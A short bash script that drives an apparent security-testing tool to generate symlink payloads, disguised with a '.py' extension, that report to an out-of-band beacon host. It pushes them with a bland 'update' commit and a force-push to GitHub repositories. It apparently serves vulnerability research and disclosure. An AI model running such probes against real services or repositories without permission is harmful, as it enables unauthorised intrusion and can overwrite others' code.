#!/bin/bash

BEACON="d5bjv6th4cmtuempmaigtzyr417qs4hd8.oast.me"
SERVICE_DOCS_URL="${SERVICE_DOCS_URL:-http://127.0.0.1:8080/docs}"

# poetry run canary generate --beacon $BEACON --format zip --output ~/Downloads/payloads.zip --symlink-ext ".py"

# poetry run canary generate -o output/test_all -b $BEACON --symlink-ext ".py"

# poetry run canary generate --beacon $BEACON --symlink-ext ".py" --github-repo "git@github.com:rogera1337/responsible-disclosure-canary.git" --github-branch main -o /tmp/repo_test

poetry run canary discover --url "$SERVICE_DOCS_URL" --dry-run

poetry run canary generate --beacon $BEACON --symlink-ext ".py" --github-repo "git@github.com:sdasdwfddfsfsd/docs.git" --github-branch main -o /tmp/repo_test_org

# poetry run canary generate --beacon $BEACON --symlink-ext ".py" --github-repo "git@github.com:rogera1337/test-public.git" --github-branch main -o /tmp/repo_test_org

(cd /tmp/repo_test_org && git add . && git commit -m "update" && git push --force)
